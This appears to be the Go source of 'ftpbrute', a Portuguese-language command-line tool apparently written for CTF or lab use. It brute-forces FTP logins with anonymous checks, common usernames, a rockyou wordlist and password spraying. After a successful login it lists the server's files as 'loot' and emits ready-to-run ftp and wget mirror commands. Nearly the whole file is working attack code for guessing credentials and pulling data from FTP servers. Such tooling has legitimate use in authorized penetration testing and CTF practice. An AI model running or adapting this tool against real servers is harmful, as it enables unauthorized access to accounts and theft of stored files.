package main

import (
	"context"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"syscall"
	"time"
)

const version = "1.0"
const toolName = "ftpbrute"
const portaPadrao = 21

var usuariosComuns = []string{
	"anonymous", "ftp", "admin", "administrator", "user", "usuario", "test",
	"teste", "upload", "uploads", "backup", "www", "web", "webmaster", "site",
	"root", "guest", "suporte", "service", "oracle", "mysql", "deploy", "dev",
}

type opcoes struct {
	comum
	tls      bool
	semAnon  bool
	recon    bool
	maxLinha int
}

func uso() {
	fmt.Fprintf(os.Stderr, `ftpbrute %s — brute force de login FTP (irmão do formbrute, para a porta 21)

USO
  ftpbrute <host[:porta]> [opções]

O que ele faz sozinho, sem flag nenhuma:
  • lê o banner, detecta se o servidor EXIGE TLS e testa acesso ANÔNIMO antes de tudo
  • usuários: %d comuns de FTP (anonymous, ftp, admin, upload, backup, www…) — ou -l/-L
  • senhas: rockyou do SecLists (as %d primeiras, -max muda), com %d sementes e as
    derivadas do usuário (ftp, ftp123, Ftp@123…) na frente
  • confirma todo acerto repetindo o login e testando uma senha aleatória no mesmo usuário
  • PARA sozinho se o servidor responder 421 (limite de conexões/tarpit)

ALVO
  <host[:porta]>    IP ou nome; porta %d por padrão
  -port <n>         porta (alternativa a host:porta)
  -tls              AUTH TLS antes de autenticar (FTPS explícito)
  -sem-anon         não testar acesso anônimo
  -recon=false      não listar a raiz depois de autenticar

CREDENCIAIS
  -l <usuario>      um usuário         | -L <arquivo>  lista de usuários
  -p <senha>        uma senha          | -P <arquivo>  wordlist (padrão: rockyou do SecLists)
  -senha-vazia      testa senha vazia (útil com -l)
  -max <n>          quantas senhas usar da wordlist (padrão %d; 0 = todas)
  -spray            uma senha para todos os usuários antes de trocar de senha (padrão com >1 usuário)
  -por-usuario      esgota a wordlist de um usuário antes do próximo

REDE E SAÍDA
  -t <n>            conexões em paralelo (padrão 4)
  -rate <n/s>       teto de tentativas por segundo (0 = sem teto)
  -timeout <dur>    timeout por conexão/comando (padrão 10s)
  -a                continua depois do primeiro acerto
  -o <arquivo>      grava as credenciais achadas (user:senha por linha)
  -v                mostra cada tentativa e a resposta literal do servidor
  -json             NDJSON em stdout (contrato em ../EVENTOS.md)

EXEMPLOS
  ftpbrute 172.20.11.5                      # anônimo + usuários comuns + rockyou
  ftpbrute 172.20.11.5 -l backup -max 0     # usuário conhecido, wordlist inteira
  ftpbrute alvo.lab:2121 -t 2 -rate 5        # serviço sensível a carga
  ftpbrute 172.20.11.5 -json | tee ctf-01/logs/ftpbrute.ndjson

Sai com 0 quando achou credencial, 1 quando não achou, 2 em erro de uso.
Brute force é ÚLTIMO recurso (ctf.md §3): se está arrastando, o vetor é outro.
`, version, len(usuariosComuns), 5000, len(senhasSemente), portaPadrao, 5000)
}

func parse(args []string) opcoes {
	var o opcoes
	fs := flag.NewFlagSet(toolName, flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.Usage = uso
	fs.IntVar(&o.porta, "port", portaPadrao, "")
	fs.BoolVar(&o.tls, "tls", false, "")
	fs.BoolVar(&o.semAnon, "sem-anon", false, "")
	fs.BoolVar(&o.recon, "recon", true, "")
	fs.IntVar(&o.maxLinha, "maxlinhas", 40, "")
	fs.StringVar(&o.usuario, "l", "", "")
	fs.StringVar(&o.listaUsuarios, "L", "", "")
	fs.StringVar(&o.senha, "p", "", "")
	fs.BoolVar(&o.senhaVazia, "senha-vazia", false, "")
	fs.StringVar(&o.listaSenhas, "P", "", "")
	fs.IntVar(&o.max, "max", 5000, "")
	fs.IntVar(&o.threads, "t", 4, "")
	fs.Float64Var(&o.rate, "rate", 0, "")
	fs.DurationVar(&o.timeout, "timeout", 10*time.Second, "")
	fs.BoolVar(&o.continuar, "a", false, "")
	fs.BoolVar(&o.spray, "spray", false, "")
	fs.BoolVar(&o.porUsuario, "por-usuario", false, "")
	fs.StringVar(&o.saida, "o", "", "")
	fs.BoolVar(&o.verbose, "v", false, "")
	fs.BoolVar(&o.jsonOut, "json", false, "")

	rest := parseComPosicional(fs, args)
	if len(rest) != 1 {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: informe exatamente um alvo\n", toolName)
		os.Exit(2)
	}
	o.alvo = rest[0]
	if h, p, err := net.SplitHostPort(o.alvo); err == nil {
		n, err := strconv.Atoi(p)
		if err != nil || n < 1 || n > 65535 {
			uso()
			fmt.Fprintf(os.Stderr, "\n%s: porta inválida em %q\n", toolName, o.alvo)
			os.Exit(2)
		}
		o.alvo, o.porta = h, n
	}
	o.validar()
	return o
}

func main() {
	o := parse(os.Args[1:])
	jsonOut = o.jsonOut
	emitBegin(os.Args[1:])

	sigCtx, cancel := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancel()
	ctx, stop := context.WithCancel(sigCtx)
	defer stop()

	addr := net.JoinHostPort(o.alvo, strconv.Itoa(o.porta))
	proto := &ftpProto{addr: addr, timeout: o.timeout, tlsAuth: o.tls}
	banner, err := proto.Preparar(ctx)
	if err != nil {
		fatal("%s não respondeu como FTP: %v", addr, err)
	}
	diga("[*] alvo: ftp://%s — %s", addr, banner)
	emit("finding", ev{
		"ftype": "ftp-servico", "sev": "info",
		"title": "serviço FTP", "detail": "banner: " + banner,
		"host": o.alvo, "port": o.porta,
		"cmds": []string{fmt.Sprintf("ftp %s %d", o.alvo, o.porta)},
	})
	if proto.ExigeTLS {
		aviso("o servidor recusa sessão não anônima sem criptografia: repita com -tls, ou o brute inteiro dará 530 por motivo errado")
	}

	m := &motor{
		o: &o.comum, p: proto, stop: stop, inicio: time.Now(),
		servico: "ftp", ftype: "ftp-credencial-fraca",
		repetir: func(t tentativa) string {
			return fmt.Sprintf("ftp -n %s %d <<< $'user %s %s\\nls\\nquit'", o.alvo, o.porta, t.usuario, t.senha)
		},
	}
	if o.recon {
		m.aoAcerto = func(ctx context.Context, t tentativa) { reconFTP(ctx, proto, &o, t) }
	}
	m.abrirSaida()
	if m.saida != nil {
		defer m.saida.Close()
	}
	if o.rate > 0 {
		tk := time.NewTicker(time.Duration(float64(time.Second) / o.rate))
		defer tk.Stop()
		m.tokens = tk.C
	}

	if !o.semAnon && o.usuario == "" && o.listaUsuarios == "" {
		if anonimo(ctx, proto, &o, m) && !o.continuar {
			emitEnd(true, "")
			os.Exit(0)
		}
	}

	usuarios, origem := escolherUsuarios(&o.comum, usuariosComuns)
	senhas, fonte := carregarSenhas(&o.comum)
	if len(usuarios) > 1 && !o.porUsuario {
		o.spray = true
	}
	if o.porUsuario {
		o.spray = false
	}
	diga("[*] usuários (%s): %s", origem, resumoLista(usuarios))
	diga("[*] senhas: %d de %s + %d sementes + derivadas do usuário", len(senhas), fonte, len(senhasSemente))
	ordem := "spray (senha × todos os usuários)"
	if !o.spray {
		ordem = "por usuário"
	}
	diga("[*] atacando em ordem de %s, %d conexões em paralelo", ordem, o.threads)

	total := len(usuarios) * (len(senhas) + len(senhasSemente) + 8)
	m.estimarRitmo(ctx, total, len(usuarios)*(len(senhasSemente)+8))
	m.rodar(ctx, usuarios, senhas, total)
	os.Exit(m.encerrar())
}

func anonimo(ctx context.Context, p *ftpProto, o *opcoes, m *motor) bool {
	for _, t := range []tentativa{{"anonymous", "anonymous@ftpbrute"}, {"ftp", "ftp"}} {
		v, det, err := p.Tentar(ctx, t.usuario, t.senha)
		if err != nil || v != vAceito {
			continue
		}
		diga("[+] ACESSO ANÔNIMO  %s : %s — %s", t.usuario, t.senha, det)
		emit("cred", ev{
			"user": t.usuario, "secret": t.senha, "type": "password",
			"service": "ftp", "target": net.JoinHostPort(o.alvo, strconv.Itoa(o.porta)), "valid": true,
		})
		listagem := ""
		if o.recon {
			if l, err := p.listar(ctx, t.usuario, t.senha, o.maxLinha); err == nil {
				listagem = l
			}
		}
		emit("finding", ev{
			"ftype": "ftp-anon", "sev": "high",
			"title":  "FTP aceita acesso anônimo",
			"detail": strings.TrimSpace("qualquer um lê o conteúdo servido. " + det + "\n" + listagem),
			"host":   o.alvo, "port": o.porta, "alvo": t.usuario,
			"cmds": []string{
				fmt.Sprintf("ftp -n %s %d <<< $'user %s %s\\nls -la\\nquit'", o.alvo, o.porta, t.usuario, t.senha),
				fmt.Sprintf("wget -m --no-passive ftp://%s:%s@%s:%d/", t.usuario, t.senha, o.alvo, o.porta),
			},
		})
		if listagem != "" {
			diga("%s", strings.TrimRight(listagem, "\n"))
			emit("loot", ev{"path": fmt.Sprintf("ftp://%s:%d/", o.alvo, o.porta), "preview": clip(listagem, 800)})
		}
		m.mu.Lock()
		m.achados = append(m.achados, t)
		m.mu.Unlock()
		return true
	}
	return false
}

func reconFTP(ctx context.Context, p *ftpProto, o *opcoes, t tentativa) {
	l, err := p.listar(ctx, t.usuario, t.senha, o.maxLinha)
	if err != nil || strings.TrimSpace(l) == "" {
		return
	}
	diga("%s", strings.TrimRight(l, "\n"))
	emit("loot", ev{
		"path":    fmt.Sprintf("ftp://%s@%s:%d/", t.usuario, o.alvo, o.porta),
		"preview": clip(l, 800),
		"bytes":   len(l),
	})
}

func clip(s string, n int) string {
	s = strings.TrimSpace(s)
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}
